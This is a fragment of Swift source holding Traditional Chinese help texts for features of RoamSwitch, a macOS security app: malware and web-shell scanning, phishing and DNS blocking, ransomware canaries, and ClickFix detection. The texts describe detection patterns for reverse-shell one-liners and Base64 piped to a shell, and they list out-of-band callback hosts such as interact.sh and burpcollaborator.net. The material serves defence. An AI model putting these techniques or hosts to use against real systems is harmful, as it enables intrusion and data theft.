                summary: "使用 FSEvents 監控從瀏覽器、Mail、Slack、Discord 等下載的檔案，以靜態特徵碼檢查與 ClamAV 進行掃描，並將威脅移至隔離區。",
                details: """
                • 監控資料夾：預設為 `~/Downloads`、`~/Desktop`、`~/Documents` 與 Mail 的下載資料夾。可透過「⚙️ 管理監控資料夾…」新增或移除。
                • 下載來源：依 macOS 附加的 `com.apple.quarantine` 擴充屬性判斷。
                • 雙層檢查：裝置端的靜態特徵碼檢查（如經典的反向殼一行指令等，即使未安裝 ClamAV 也能運作）加上 ClamAV 掃描。靜態特徵碼一旦命中就會隔離，不受 ClamAV 判定影響；若 ClamAV 結果不一致，通知會提及可能是誤判。
                • 隔離：威脅會被移至 `~/Library/Application Support/RoamSwitch/Quarantine/`（絕不會刪除）。若移動失敗，通知會顯示隔離失敗，並要求您手動刪除該檔案。
                • EICAR 測試檔：業界標準且無害的測試特徵碼不會被隔離或封鎖，也不會發出通知橫幅；只會被記錄於通知歷史（feat_notification_history）。
                • 首次資料夾存取：在 macOS 的權限提示出現之前，會先顯示一次性說明，告知這是此掃描功能所需的合法權限。
                • Pickle 格式 AI 模型警告：請參見 feat_ai_model_guard。
                """,
                recommendation: "安裝並啟用 ClamAV，並將任何自訂的瀏覽器下載資料夾加入監控資料夾清單。"
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Web Shell 與惡意 Web 程式碼偵測（PHP / JS / JSP / ASP / .htaccess）(Pro)",
                summary: "用不使用正規表示式的小型規則語言，偵測 Web 應用層的惡意程式碼（Web Shell、混淆的注入程式碼、偽裝成圖片的 PHP、.htaccess 濫用）。開發用的 Web 資料夾也會每天掃描一次，並可手動掃描。",
                details: """
                • 規則來源：三層，即產品內建的規則、帶簽章的每日來源（僅接收；儲存到 `~/Library/Application Support/RoamSwitch/web_rules.json`）以及使用者自訂規則（`~/Library/Application Support/RoamSwitch/rules.d/*.json`）。使用者自訂的規則檔案，只有擁有者為自己或 root、且群組和其他人不可寫時才會讀取。
                • 檢查所寫內容：規則檔案的 JSON Schema 可在設定中透過「匯出 Schema」寫出（`~/Library/Application Support/RoamSwitch/web_rules.schema.json`）。在編輯器中指定它，即可補全鍵並提示拼寫錯誤。「檢查規則檔案…」會針對所選檔案顯示可用規則數、拼寫錯誤（遇到未知的鍵會附上最接近的已知鍵作為建議），以及它會取代哪些現有規則。自訂規則以相同的 id 取代內建規則或來源規則時，設定中會以備註而非警告顯示。
                • 即時偵測：對 Web 與郵件防護（feat_webmail_download_guard）所監視資料夾中儲存或變更的 Web 檔案，在同一次靜態檢查中套用。與 Linux 版不同，無法在存取前阻止，全部為事後偵測（不使用 EndpointSecurity）。
                • 開發用 Web 資料夾：`~/Sites`、`/Library/WebServer/Documents`、`~/Herd`、`~/Library/Application Support/Herd`、`/Applications/MAMP/htdocs`、`~/Library/Application Support/Local`、`~/Local Sites`、套件 CVE 比對的目標資料夾，以及 Web 與郵件防護的監視資料夾，每天掃描一次，也可手動掃描。每天一次的掃描不會進入 `node_modules`（相依套件）和 `.git`（監視資料夾的即時偵測，以及手動指定資料夾的掃描會檢查 `node_modules`）。`tests`、`fixtures` 等測試用資料夾不套用規則。
                • PHP 工作階段資料夾：同一次檢查會讀取 PHP 工作階段資料夾（Homebrew、MAMP、Herd 的 php.ini 中的 `session.save_path`；未指定時為 `/tmp`、`/private/var/tmp` 和暫存資料夾；MAMP 的 `tmp/php`）中以 `sess_` 開頭的檔案。只列出資料夾內容，不深入子資料夾，也不會開啟不以 `sess_` 開頭的檔案。在 upload_progress 的值中混入 PHP 程式碼的工作階段檔案為 critical，工作階段值中帶有 PHP 起始標籤的為 high。critical 會移入隔離庫，high 只通知。
                • 網域檢查：設定中的「檢查網域」會檢查所輸入網域（最多 20 個）的 SPF、DMARC、MTA-STS 與註冊到期日，並以參考方式顯示 CAA 與 DNSSEC。預設不查詢任何內容，只有輸入網域並按下按鈕時才會執行。這台 Mac 的 `dig` 向解析器查詢 TXT、CAA、DS 與 MX 記錄，`curl` 向該 TLD 註冊局的 RDAP 伺服器查詢（先讀取 IANA 的公開清單，其中不含網域名稱），對有 MX 與 `_mta-sts` TXT 記錄的網域還會向該網域自己的 mta-sts 主機查詢。結果只顯示在畫面上，不儲存，也不定期執行。
                • 隔離：預設只有 critical 的偵測會走與其他威脅相同的流程（移入隔離庫，可在「管理隔離檔案」中還原或刪除）。high 只有通知、掛鉤和設定中的清單，不會動檔案（也可改為「隔離 critical 和 high」或「不隔離（僅通知）」）。medium 和 low 僅回報，保留在通知歷史中。被「排除並還原」的檔案，Web 規則不會再次偵測（與 ClamAV 的排除是不同的清單）。
                • 偵測後掛鉤：把可執行檔放在 `~/Library/Application Support/RoamSwitch/hooks/post-detection`，每次偵測都會執行它，並透過標準輸入傳入 JSON（要求擁有者為自己或 root，群組和其他人不可寫，其上層資料夾也一樣；30 秒後中止）。
                • 帳號處置（預設關閉）：在設定中啟用後，對於檔案已被移入隔離庫的偵測，會停用該檔案擁有者的登入 shell（保留 high 或隔離失敗時不做任何事）。需要管理員密碼確認，對已登入的使用者、root 以及 UID 小於 501 的帳號不做任何事。原來的 shell 會被記錄，可在設定中還原。
                • 限制：最大 64MB 的檔案會完整檢查（更大的檔案檢查開頭與結尾各 4MB，圖片只檢查兩端），且依固定的詞語序列比對，因此無法追蹤透過組合變數名稱等方式拆開的字串。
                """,
                recommendation: "如果 Mac 上有開發用的 Web 資料夾，請啟用 Pro 並保持預設設定。認為是誤判的檔案，從隔離庫還原後不會再被偵測。"
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "事件轉送（SIEM·syslog·Webhook）(Pro·預設關閉)",
                summary: "把 RoamSwitch 記錄的事件和通知轉送到您自己填寫的目標（syslog、JSON Lines 檔案、帶簽章的 Webhook）。預設關閉，不傳送任何內容。",
                details: """
                • 傳送的內容：僅有主機名稱、事件 ID、時間、類型、嚴重程度、規則、採取的措施、程序 ID 和程序名稱、摘要。不會傳送檔案內容、螢幕和輸入的文字。RoamSwitch 一方沒有任何目標。
                • 目標：syslog（`udp://`、`tcp://`、`tls://`；格式為 RFC 5424 或 CEF；TCP/TLS 採用附位元組數或換行分隔）、JSON Lines 檔案（0600，依大小輪替）、帶簽章的 Webhook（使用 macOS 內建的 curl；位址和 HMAC-SHA256 金鑰儲存在鑰匙圈中，透過標準輸入而不是參數交給 curl）。
                • TLS：驗證憑證鏈和主機名稱，無法驗證則不傳送。可用 PEM 檔案指定私有 CA，此時只信任該 CA。
                • 失敗時：TCP、TLS 和 Webhook 的事件進入磁碟佇列（0600，依大小和時間設上限，重新啟動後仍保留），並以逐漸變長的間隔重送。UDP 和檔案不重送。結束應用程式時尚未送出的事件，會為需要重送的目標保留在佇列中。
                • 安全措施：程序名稱、命令列等攻擊者可控的字串會依各格式跳脫，換行等控制字元會變成 `\\xNN`，無法混入偽造的記錄。
                • 設定：選單→惡意軟體防護→「事件轉送(SIEM)…」。「傳送測試」可在儲存前確認目標。僅在 Pro 授權有效時執行。
                • 與 Linux 版的差異：格式、設定項目、重送行為和內部位址的分類相同。Linux 版的組織策略（Fleet）指定目標，Mac 版沒有。
                • 拒絕內部位址：開啟「不傳送到內部位址（迴路、區域網路、鏈路本機、雲端中繼資料）」時，syslog 和 Webhook 的目標若是內部位址（包括 CGNAT 和唯一本機位址），則不傳送。名稱形式的目標在傳送前解析，檢查傳回的所有位址，只連線已檢查的位址。要傳送到區域網路內的 SIEM，請把它的位址或 CIDR 寫入「即使是內部位址也可傳送的目標」。新建設定時預設開啟。由舊版本儲存了目標的設定只遷移一次：在 App 啟動時和重新讀取轉送設定時，把正在使用的內部位址加入「即使是內部位址也可傳送的目標」後開啟，並把加入的位址記入通知歷史（若在轉送關閉期間遷移，則在下次開始轉送時記入）。以位址書寫的目標，即使轉送關閉也會遷移。有以名稱書寫的目標時，等轉送進入傳送狀態（開啟且 Pro 有效）後再解析名稱並遷移。無法解析名稱時，保持關閉並通知一次，下次開始轉送時再試。之後若在設定視窗中關閉，則保持關閉。
                • 暫停傳送目標：每次重送的等待時間都會稍作錯開。TCP、TLS 或 Webhook 目標連續 5 次傳送失敗時，暫停向其傳送 30 秒；持續失敗則暫停時間加倍（最長 10 分鐘）。暫停期間的事件放入重送佇列，設定視窗會顯示這一情況。
                """,
                recommendation: "如果有 SIEM 或 syslog 伺服器，並希望事件也保存在本機之外，請啟用。僅個人使用的話保持關閉即可。"
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "危險 AI 模型格式（Pickle / PyTorch）下載警告 (Pro)",
                summary: "當從 Hugging Face、Civitai 等下載 `.pkl` / `.pickle` / `.pt` 模型檔時，會警告 Pickle 格式在載入時可能執行任意程式碼，並建議改用 SafeTensors / GGUF 格式。",
                details: """
                • 偵測方式：檢查透過網頁與郵件保護（feat_webmail_download_guard）所監控資料夾下載檔案的副檔名。
                • 風險：Python 的 Pickle 在反序列化時可執行任意程式碼，因此僅僅載入惡意模型就可能危害 Mac。
                • 行為：僅發出警告，不會隔離該檔案（若同時被 ClamAV 或靜態特徵碼判定為威脅，仍會照常隔離）。
                """,
                recommendation: "不要載入來源不明的 Pickle / PyTorch 模型，請改用 `.safetensors` 或 `.gguf` 格式的模型。"
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "隔離檔案管理（隔離區、還原、刪除、掃描排除）",
                summary: "被 ClamAV 或靜態特徵碼檢查標記的檔案絕不會被刪除，而是保留在隔離區。隔離管理員可讓您查看原因、還原至原始位置、徹底刪除，或將某個路徑排除於未來的掃描之外。",
                details: """
                • 開啟方式：「惡意軟體防護 (XProtect & ClamAV)」→「📦 管理隔離檔案…」，或在網頁與郵件保護下選擇「📦 開啟隔離管理員…」。
                • 位置：`~/Library/Application Support/RoamSwitch/Quarantine/`，並附有原始路徑、威脅名稱與隔離時間等中繼資料。除非您明確選擇「徹底刪除」，否則不會移除任何檔案。
                • 還原：將檔案放回原始位置；僅在您確定沒有感染時使用。
                • 排除並還原：確定為誤判時，將檔案還原並將該確切路徑排除於未來的 ClamAV 掃描之外。排除清單顯示在同一個視窗的「已從掃描中排除的路徑」中，可用「取消排除」復原。
                • 徹底刪除：經確認後刪除，此動作無法復原。
                • MCP 工具 `get_quarantine_status` 可列出所有隔離中的檔案。
                """,
                recommendation: "刪除您不認識的檔案，只有像自己的指令碼或開發用執行檔這類確定為誤判的情況，才使用「排除並還原」。"
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Apple XProtect 狀態 & 檔案／應用程式安全性檢查",
                summary: "顯示 Apple 內建的 XProtect 惡意軟體防護的特徵庫版本與運作狀態，並檢查任意檔案或應用程式的公證狀態、簽署者、Team ID 與下載隔離屬性。免費版即可使用。",
                details: """
                • 開啟方式：「惡意軟體防護 (XProtect & ClamAV)」→「Apple XProtect (惡意軟體偵測與清除)」→「查看 XProtect 執行狀態…」／「檢查檔案/應用程式安全性…」。
                • 檢查項目：是否經 Apple 核准（公證／Gatekeeper）、簽署者、Team ID、網頁下載隔離屬性（`com.apple.quarantine`）與路徑。
                • 用途：在首次開啟應用程式前，確認它是否由合法開發者簽署並公證。
                """,
                recommendation: "在開啟來源不明的應用程式前先進行檢查，未經核准或未簽署的內容請不要開啟。"
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "DNS 威脅防護（攔截惡意網站與 C2）(Pro)",
                summary: "套用安全 DNS 解析服務（Quad9、Cloudflare、AdGuard、CleanBrowsing），在 DNS 階段就攔截對惡意軟體 C2 伺服器與釣魚網站的名稱查詢。",
                details: """
                • 供應商：Quad9（9.9.9.9 / 149.112.112.112）、Cloudflare Security（1.1.1.2 / 1.0.0.2）、AdGuard DNS（94.140.14.14 / 94.140.15.15，同時攔截廣告與追蹤器）、CleanBrowsing Security（185.228.168.9 / 185.228.169.9）。
                • 政策：「僅在不受信任Wi-Fi套用（推薦）」或「在所有網路中一律套用（包含受信任網路）」。
                • 內部運作：特權輔助工具會切換目前使用中網路服務的 DNS 伺服器，回到受信任網路時會恢復原本的 DHCP／手動 DNS 設定。
                • 狀態顯示：選單會顯示「🟢 安全DNS生效中」或「🏠 受信任網路（使用路由器預設DNS）」。未使用安全 DNS 時會顯示原因(已關閉、此網路無法連線到提供者、正在使用 VPN 的 DNS、終止開關正在阻斷通訊等)。Mac 安全稽核和防護狀態視窗也會顯示相同的狀態。
                • 連線 WireGuard VPN 時:如果設定檔中有 `DNS`,連線期間使用 VPN 的 DNS,不使用安全 DNS。能否攔截惡意網站取決於 VPN 的 DNS。選單和防護狀態視窗會顯示「正在使用 VPN 的 DNS」,不會傳送通知。中斷連線後會依照 DNS 威脅防護的設定自動恢復。設定中沒有 `DNS` 時以及使用 Tailscale 時,會繼續使用安全 DNS。
                """,
                recommendation: "為避免公共 Wi-Fi 上的假 DNS（DNS 挾持）與惡意網域，建議先從 Quad9 加上「僅在不受信任Wi-Fi套用（推薦）」政策開始。"
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "連結保護（偵測並封鎖釣魚連線：系統延伸功能、支援 DoH、警告模式故障關閉）(Pro)",
                summary: "根據已知詐騙網域的威脅情資與品牌仿冒偵測，無論使用何種瀏覽器或應用程式，都在裝置上封鎖與釣魚及詐騙網站的連線。以內容過濾系統延伸功能運作，在延伸功能獲得核准前，會以 /etc/hosts 黑洞作為備援。",
                details: """
                • 模式：「關閉」「先詢問（無回應則攔截）」與「自動攔截明顯的釣魚網站（建議）」（預設值）。可在「惡意軟體防護」→「連結保護（釣魚連線偵測）(Pro)」中切換。
                • 攔截對象：僅限明確的情況，也就是威脅情資中收錄的網域，或是用相似字元、數字、符號或連字號仿冒品牌名稱。子網域仿冒、高風險 TLD 等則視為警告。判定引擎與情資與 Linux 版共用。品牌仿冒的判定方式：把相似字元、數字與符號換成相近的 ASCII 字母，去掉連字號等符號後，與品牌名比較。會檢查主機名稱的所有標籤，punycode（xn--）的名稱會先還原為 Unicode。受保護的品牌共 51 個。品牌自身網域之下的名稱，以及只有機構才能註冊的網域（.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk）之下的名稱，不按品牌仿冒判定。
                • 系統延伸功能（建議）：內容過濾系統延伸功能 `RoamSwitchLinkFilter` 會在名稱解析後檢查 TCP 連線。除了作業系統解析出的主機名稱外，也會讀取 TLS ClientHello 中的 SNI，因此即使瀏覽器使用自己的 DoH / DoT 也能判定。在攔截模式下，會捨棄看不到 SNI 的 QUIC（UDP 443），讓瀏覽器回退到 TCP。首次使用須在「系統設定」中核准。
                • JA3 指紋：對於能讀取到 SNI 的 TLS 連線，也會計算用戶端的 JA3 雜湊值。情資的更新中不包含 JA3 清單，因此只依網域進行判定。
                • 安全測試回呼伺服器：與 interact.sh、oast.*、burpcollaborator.net、oastify.com、dnslog.cn、ceye.io 等弱點檢測工具用來確認攻擊是否成功的伺服器連線時，只會發出通知。在任何模式下都不會阻擋或暫停該連線。
                • 警告模式（故障關閉）：相符的連線會被暫停，並顯示允許／封鎖通知與最前端面板，依您的回答恢復或捨棄該連線。若約 8 秒內沒有回應，該連線就會被封鎖。此結果不會被快取，因此下次嘗試時會再次詢問。您實際做出的選擇則會被記住。警告模式需要系統延伸功能。
                • hosts 備援：在延伸功能尚未生效期間，攔截模式會由特權輔助工具將網域以 `0.0.0.0` 寫入 `/etc/hosts` 的受管理區段。
                • 威脅情資：每天取得一次，僅接收（不傳送任何識別碼），並以專屬的 Ed25519 情資金鑰驗證（與應用程式更新金鑰分開）。關閉「自動更新」後對外流量為零，仍可依靠內建資料與同形異義字偵測運作。
                • 非 Pro 版：模式會被保存，但不會執行任何攔截。
                • 系統延伸功能等待批准超過 10 分鐘後,會發送一則通知(三天最多一次)。等待期間,選單中的連結保護項目會帶有 🟡 與「系統延伸功能等待批准」,`get_guard_status` 中的 linkGuard 為 partial(原因 system_extension_not_approved)。這段期間只靠 /etc/hosts 清單運作,無法攔截使用加密 DNS(DoH)的瀏覽器的連線。請在「系統設定」>「一般」>「登入項目與延伸功能」中批准。
                """,
                recommendation: "保持預設的自動攔截並核准系統延伸功能，是最可靠的保護方式。若內部工具遭誤攔截，可使用通知中的「本次允許（5 分鐘）」。"
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "連結安全性診斷（手動檢查，Zero Telemetry）",
                summary: "在瀏覽器中開啟可疑網址之前，完全在裝置端進行分析，依 Unicode 同形異義字、子網域仿冒、高風險 TLD、明文 HTTP、直接使用 IP 等因素，以百分制評估危險程度。免費版即可使用。",
                details: """
                • 開啟方式：「惡意軟體防護」→「🔗 手動檢查連結…」，或 MCP 工具 `audit_url_safety`。
                • 透過 MCP：工具 `audit_url_safety` 執行相同的分析，預設只在這台 Mac 上進行。在此視窗中開啟「讓 AI 工具（MCP 的 audit_url_safety）也檢查重新導向目標和電子郵件的 DNS」（預設關閉）後，對 AI 交來的連結還會追蹤重新導向、讀取憑證日期並查詢電子郵件的 DNS，絕不連線到內部位址，每分鐘最多 10 次。
                • 防禦化位址：可直接貼上威脅報告中寫成 `hxxps://example[.]com` 的位址，分析前會先還原為原始位址。
                • 同形異義字：偵測使用西里爾字母、希臘字母等外觀相似字元的仿冒（Punycode / `xn--`）。
                • 子網域仿冒：分析像 `apple.com.login-verify.xyz` 這類混入知名品牌名稱的結構。
                • 高風險 TLD：對於 `.xyz`、`.top`、`.tk`、`.icu` 等常見於一次性釣魚攻擊的 TLD 進行扣分。
                • 明文 HTTP 與直接 IP：警告登入頁面使用未加密 HTTP，以及使用裸 IP 位址的網址。
                • 威脅情資來源：若主機（或其上層網域）在連結保護所用的同一威脅情資來源中，會判定為危險，並視為連結保護會攔截的連結。比對只讀取本機已有的來源檔案，不會連線。
                • 通訊範圍：網址不會傳送到外部分析 API，因此機密網址與權杖不會傳給開發者或第三方分析服務。僅在您手動檢查連結時，才會向輸入的網址及其重新導向目標送出 HEAD 請求，以確認連結指向哪裡（不擷取頁面本文，不傳送 Cookie 與 Referer）。如果重新導向的目標是本機或內部網路的位址（迴路、私有、雲端中繼資料），就不會連線，在此停止並在畫面上說明原因。檢查電子郵件地址時，還會查詢該網域的 MX、SPF 與 DMARC DNS 記錄。
                """,
                recommendation: "收到郵件或聊天訊息中的可疑連結時，請勿直接點擊，先以連結安全性診斷檢查。"
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "勒索軟體誘餌檔案偵測 & 自主氣隙圍堵與程序凍結 (Pro)",
                summary: "在您的使用者資料夾中放置隱藏的誘餌（canary）檔案。一旦其中任何一個遭修改、刪除或重新命名，會立即自動斷網、拒絕來自外部的共享連線，並暫停（SIGSTOP）可疑的程序。",
                details: """
                • 誘餌檔案：`~/Library/Application Support/RoamSwitch/CanaryGuard/` 中有四個，另外在文稿、桌面、下載項目與圖片資料夾中有以 `.roamswitch_security_canary_do_not_delete` 開頭的隱藏檔案。每個檔案的 SHA-256 會被記錄為基準值。
                • 偵測方式：結合即時 kqueue 監控與每 60 秒的定期檢查。每個檔案有 10 秒的冷卻時間，避免同一波事件被重複處理。過去 60 秒內遭修改的真實檔案也會被記錄為可能受影響。
                • 自動回應：（1）套用「應用程式防火牆」鎖定 （2）氣隙圍堵（pf 封鎖所有流量並關閉 Wi-Fi 無線電，feat_airgap_containment） （3）拒絕來自外部的檔案共享（SMB）與螢幕共享連線 （4）以 SIGSTOP 暫停可疑程序而非強制結束 （5）發出緊急警示並顯示最前端的緊急視窗。隔離期間遠端登入（SSH）不會停止，由 pf 的全面封鎖丟棄來自其他裝置的連線。
                • 為何暫停而非結束：網路已經被切斷，因此暫停的程序無法造成進一步損害。若確認是誤判，解除時會以 SIGCONT 恢復該程序，不會遺失任何資料。
                • 找回檔案：緊急視窗會顯示指向 No More Ransom 與日本警察廳頁面（兩者彙整了免費解密工具）的連結，以及前者的 QR 碼（隔離期間這台 Mac 無法開啟）。只有部分已被分析清楚的勒索軟體才有解密工具，RoamSwitch 本身不會解密檔案。
                • 解除時：網路與 Wi-Fi 會恢復，暫停的程序會被恢復執行，遭竄改的誘餌檔案也會重新產生。
                • 通用偵測（熵分析，Pro）：即使加密沒有碰觸誘餌檔案，也能根據寫入 `Documents`、`Desktop`、`Downloads`、`Pictures` 的檔案內容偵測出來。整個檔案的夏農熵達到 7.92 以上的檔案，在 5 秒內達到 20 個以上時，會被視為大規模加密的突發。為了因應只加密檔案開頭、或每隔一個 4KiB 以上的區塊加密一次的方式，還會檢查每個 4KiB 的區間：有 2 個以上區間達到 7.9 以上、且大小在 16KiB 以上的檔案也會計入。壓縮格式的檔頭完好的檔案（ZIP、PDF、JPEG 等）不在檢查範圍內。區間判定不用於建置產物（`.o`、`.a`、`.rlib`、`.rmeta`、`.so`、`.dylib`、`.class`、`.pyc`、`.wasm` 等）以及 `target` 資料夾內的檔案。針對更小的區塊，還會把檔案開頭的 256KiB 依 256 位元組切成區間：看起來像隨機數的區間（7.0 以上）占全部區間的 5%～30%，並以 4 個區間以上的同一間隔（例如每 2KiB 中的 256 位元組）出現 8 處以上、且大小在 16KiB 以上的檔案也會計入。像 PDF 或資料庫裡的壓縮資料那樣，看起來像隨機數的區間只連成一整塊的檔案不計入。只加密 16 位元組這類更細的區塊的方式，兩種判定都看不到。若要只關閉這兩種區間判定、保留整個檔案的判定，請執行 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`。實測中，這些資料夾裡的 3,531 個真實檔案沒有出現額外的偵測。用 150 個真實檔案模擬只加密開頭、以及每隔一個 4KiB 以上的區塊加密一次的情形，整個檔案的數值偵測到 0～35%，區間判定偵測到 100%。 256 位元組的判定在一台 Mac 的 1,026,286 個一般檔案（應用程式、函式庫、快取、Homebrew、開發資料夾）中沒有偵測到，在把 150 個真實檔案每 2KiB 中的 256 位元組替換成隨機位元組的模擬中，150 個全部偵測到。之後 RoamSwitch 以「偵測設定在 App 之外被變更」向您確認時，請按「使用變更」；在此之前仍使用原來的值。
                • 通用偵測的動作：勒索軟體規則（如熵分析偵測）只有在寫入程序或其父程序執行不屬於任何套件的新程式碼（一天內放在暫存檔案夾、下載項目、共享檔案夾、外接卷宗或快取中的程式碼）時，才會暫停程序。此時會暫停執行該程式碼的程序、它啟動的程序以及上方的互動式 shell；暫停會一直持續，直到有人恢復或結束。其他情況下不會停止任何程序：它們會切斷網路（Air-Gap）並發送通知；對部分模式只做記錄，也不切斷網路。誘餌檔案偵測在能確定寫入程序時會暫停該程序。
                • 沒有完整磁碟取用權限時:RoamSwitch 讀不到寫入的內容,就無法確認一陣改寫是不是加密。此時會記錄這一陣改寫(`get_incident_timeline` 中的 `record_only_content_unread`),並且每天通知一次;無論寫入方的型態如何,都不會啟動 Air-Gap,也不會暫停程序。要讓它檢查內容,請在系統設定的「隱私權與安全性」→「完整磁碟取用權限」中開啟 RoamSwitch。
                • 預設值：首次啟用 Pro 時自動開啟。事件記錄可透過 MCP 工具 `get_canary_status` 取得，並可在選單中使用「勒索軟體防禦模擬測試（驗證運作）」安全地測試。
                • 放置數量:選單項目會顯示「已放置 N/M」。一個都沒放成時會帶 ⚠️ 並顯示原因。憑證蜜標同樣如此,會統計未放置的原因(已有真實檔案、存在符號連結、寫入失敗),並顯示在 `get_honeytoken_status` 的 placement 中。
                """,
                recommendation: "為保護重要資料免受未知勒索軟體侵害，請保持開啟，且不要刪除隱藏的誘餌檔案。"
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "勒索軟體復原（從事前快照中逐檔取出）",
                summary: "為了回到加密之前的狀態，RoamSwitch 會定期建立 APFS 本機快照，只把需要的檔案取出並複製到其他位置。不會覆蓋目前的檔案。",
                details: """
                • 事前快照：與偵測無關，預設每 6 小時建立一次（可選：關閉/1/3/6/12/24 小時）。偵測之後建立的快照，可能已經包含被加密的檔案。
                • 偵測時快照：誘餌檔案被觸發時也會建立，但可能包含已加密的檔案，不建議作為復原來源。
                • 保留模式：當偵測時快照是最新的快照時（最長 7 天），會暫停建立新的事前快照並暫停清理舊快照，避免加密前的最後一代被擠掉。
                • 取出：在選單中選擇「勒索軟體復原…」，即可把建議快照（仍然存在的最新事前快照）中的檔案或檔案夾複製到 `~/RoamSwitch-Recovered/<快照ID>/`。不會覆蓋既有檔案，也不提供整體回復。復原一律由人工手動進行。
                • 寫入前的副本（保管庫）：保管庫開啟時，受保護資料夾（文件、桌面、圖片、下載項目）中的檔案在每次被改寫或刪除之前，其原始內容會被複製到保管庫。攻擊過程中可用空間減少時，macOS 可能會刪除本機快照（在虛擬機中的測量：改寫量超過可用空間時，約 41 秒後）。因此，要找回檔案，請先從「勒索軟體復原…」視窗上方的副本取出到 `~/RoamSwitch-Recovered/vault/`，副本不涵蓋的檔案再從快照中取出。快照只是輔助手段。
                • 限制：macOS 可能會在約 24 小時後自動刪除本機快照（可用空間不足時更早），已經不存在的快照無法使用。取出檔案需要在「完全取用磁碟」中允許 RoamSwitch（建立快照不需要）。
                • MCP：唯讀的 `get_ransomware_recovery_snapshots` 可查看清單與建議項（無法執行復原）。
                • Pro: 此視窗（清單與取出檔案）和 MCP 工具屬於 Pro 功能。快照的建立本身在非 Pro 下也會執行。
                • 建立快照失敗(`tmutil localsnapshot` 失敗)時,原因會顯示在「勒索軟體復原…」視窗與 `get_ransomware_recovery_snapshots` 的 lastSnapshotError 中。連續失敗 3 次後會發送一則通知。成功後消失。
                """,
                recommendation: "為防範勒索軟體，請保持事前快照開啟。發現受損後，請先中斷網路，再從「建議」的事前快照（而非偵測時快照）中取出檔案。"
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "XProtect 偵測到惡意軟體時自動斷網 (Pro)",
                summary: "當 Apple 內建的 XProtect 實際偵測到或清除惡意軟體時，立即緊急全面斷網。只有當 RoamSwitch 的 Endpoint Security 擴充功能收到 XProtect 的偵測或清除事件時，才會斷網。對於 Gatekeeper 封鎖未簽署 App 的情況不會斷網，也不會發出通知（保留在通知歷史中）。",
                details: """
                • 訊號來源：RoamSwitch 的 Endpoint Security 擴充功能收到的 XProtect 偵測或清除事件（帶有惡意軟體名稱、路徑、簽署版本與事件識別碼的結構化事件）。沒有惡意軟體名稱的事件不會斷網。同一事件只斷網一次。
                • 擴充功能未執行時（尚未核准、macOS 低於 13 等）：不會斷網。作為備用，透過 `/usr/bin/log stream` 讀取 Gatekeeper 的判定記錄，若有 XProtect 的偵測結果行（帶有惡意軟體名稱與檔案），則發出顯示該名稱與檔案的高重要度通知。僅憑記錄中的一行，不會斷網。擴充功能執行時，記錄行會等待 60 秒，若沒有收到事件，則發出同樣的通知。
                • 阻斷條件：僅當收到上述事件時，才執行氣隙隔離（包括關閉 Wi-Fi 無線）。無論網路的信任等級為何都會觸發。
                • 與 Gatekeeper 的差異：日常的 Gatekeeper 事件，例如封鎖開發者自己建置的未簽署程式，不會發出通知，只保留在通知歷史中。
                • 一致性：與手動的「Mac 安全日誌審計」共用相同的分類邏輯。
                • 這不是執行前的攔截，而是「偵測後立即隔離」。
                • 預設值：首次啟用 Pro 時自動開啟（並會顯示一次性提示，說明自動斷網已啟用）。狀態可透過 MCP 工具 `get_runtime_threat_status` 取得，並可用「惡意軟體偵測聯動 Air-Gap 模擬（功能測試）」測試。所用的 Endpoint Security 擴充功能需要在系統設定中核准。
                """,
                recommendation: "請保持開啟，作為與 Apple 自身惡意軟體引擎連動的自動防禦。經常執行自己開發的未簽署應用程式也不會觸發，因為單純的 Gatekeeper 封鎖絕不會斷網。"
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "ClickFix 防護 — 偵測到可疑終端機指令時自動封鎖 (Pro，預設關閉)",
                summary: "從您的殼層歷史記錄中偵測 ClickFix 手法──假冒的驗證碼或錯誤頁面誘導您自行貼上並執行指令，並斷網以阻止正在進行中的多階段攻擊。",
                details: """
                • 監控範圍：僅監控 `~/.zsh_history` 與 `~/.bash_history` 新增的行（既有歷史記錄不列入監控）。
                • 判斷模式：（1）已知的反向殼一行指令（與靜態特徵碼檢查共用）（2）將 Base64 解碼的內容直接透過管線傳給殼層或 `osascript` 的雙重間接手法。像 Homebrew 等合法安裝程式所使用的單純 `curl ... | bash` 刻意不會被標記。
                • 回應方式：氣隙圍堵（不會關閉 Wi-Fi 無線電），最多 10 分鐘後自動恢復。通知會建議您檢查 Keychain、瀏覽器儲存的密碼與加密貨幣錢包。
                • 已知安裝程式例外：若指令中的 URL 與 rustup、Docker、Homebrew、uv(astral)、deno、bun、nvm 等已知官方安裝程式相符,則只會發送提示性通知（ℹ️）而不斷網,避免開發者的正常安裝作業被誤判為氣隙圍堵。
                • 為何是事後處理：指令出現在歷史記錄時已經執行過了，但立即斷網仍可能阻止正在進行中的第二階段下載、即時反向殼連線或憑證外洩。
                • 為何 Gatekeeper 無法阻止：這是您自己合法的殼層，完全依照您輸入的內容執行，因此程序本身看不出任何異常。
                • 互補功能：剪貼簿保護（feat_secret_leak_auditor）會在複製當下就攔截該指令，涵蓋貼到指令碼編輯器、Spotlight 等 Terminal 以外的位置。
                • 預設關閉：由於這是一種相對較新的啟發式判斷方式，並會自動斷網，因此設為自行開啟。
                • 能偵測到的時間點有限:zsh 的預設設定下,執行的指令要到 shell 結束時才寫入歷史檔,所以要等到關閉「終端機」分頁後才會被偵測到(實測;「終端機」設定的 `~/.zsh_sessions/*.historynew` 在 shell 運行期間也一直是空的)。在 `~/.zshrc` 中加入 `setopt INC_APPEND_HISTORY`,即可在指令執行後立刻偵測到。這項限制會顯示在啟用對話框、選單項目與 `get_guard_status` 的說明中。
